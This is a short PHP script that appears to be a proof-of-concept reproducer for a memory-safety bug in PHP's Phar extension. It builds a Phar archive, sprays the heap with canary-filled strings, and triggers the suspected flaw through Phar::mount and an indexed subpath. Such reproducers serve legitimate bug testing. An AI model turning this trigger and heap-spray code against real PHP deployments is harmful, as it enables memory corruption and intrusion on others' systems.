<?php
$canary = hex2bin(getenv('RECLAIM_CANARY'));
$canary_len = strlen($canary);

$dir = __DIR__ . '/23418';
$phar = $dir . '/base.phar';
@unlink($phar);
$p = new Phar($phar);
$p->addFromString('x.txt', 'x');
$p->setStub('<?php __HALT_COMPILER(); ?>');
unset($p);

@mkdir($dir . '/mnt/s2', 0777, true);

$spray = [];
$pad = str_pad($canary, 7, "\x00");
for ($i = 0; $i < 500; $i++) {
    $spray[] = substr($pad, 0, 7) . chr($i & 0xff);
}

$p = new Phar($phar);
Phar::mount('phar://' . $phar . '/m', $dir . '/mnt');

try {
    $p['m/s2/'];
} catch (\Throwable $e) {}

exit(0);
